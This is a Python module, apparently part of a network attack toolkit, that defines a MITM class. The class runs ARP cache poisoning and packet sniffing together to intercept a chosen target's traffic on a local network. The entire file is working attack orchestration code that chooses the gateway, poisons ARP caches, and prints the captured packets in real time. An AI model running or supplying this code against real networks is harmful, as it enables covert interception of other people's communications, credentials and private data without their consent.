from scapy.config import conf
from scapy.interfaces import NetworkInterface

from . import arpspoof
from . import packetsniff
from . import utils


# TODO: move ip forwarding into here??
class MITM:
    """Run ARP spoofing and packet sniffing together as a complete MITM attack.

    Attributes:
        target: IPv4 address of target host
        iface: network interface to run spoofer and sniffer on
        gateway: default gateway of this client and the target host
    """

    def __init__(
        self,
        target: str,
        gateway: str | None = None,
        iface: NetworkInterface | None = None,
    ):
        self.target = target
        self.iface = iface if iface is not None else conf.iface
        self.gateway = gateway

    def attack(self):
        """Initiate a MITM attack.

        Starts ARP spoofing with the given instance attributes, initiates packet sniffing,
        then joins the packet sniffer into the main thread.

        Packet sniffing results are printed in realtime until KeyboardInterrupt is received,
        at which point both the sniffer and spoofer are destructed gracefully.
        """
        gateway = self.gateway or utils.get_gateway_address(self.iface)
        spoofer = arpspoof.Spoofer(self.target, gateway, self.iface)
        # TODO: allow filter to be controlled by caller?
        sniffer = packetsniff.Sniffer(
            self.iface,
            bpf_filter=f"ip host {self.target} and ether dst {self.iface.mac}",
        )
        print(
            f"starting attack... iface={self.iface.name}, target={self.target}, gateway={gateway}"
        )

        # TODO: extract for more flexibility (use MITM without blocking?)?
        try:
            print("-> poisoning ARP caches ...")
            spoofer.start()
            print("-> sniffing: press Ctrl-C to stop")
            sniffer.start()
            sniffer.join()
        except KeyboardInterrupt:
            print("\n-> cleaning up...")
        finally:
            sniffer.stop()
            spoofer.stop()
            # TODO: summary?
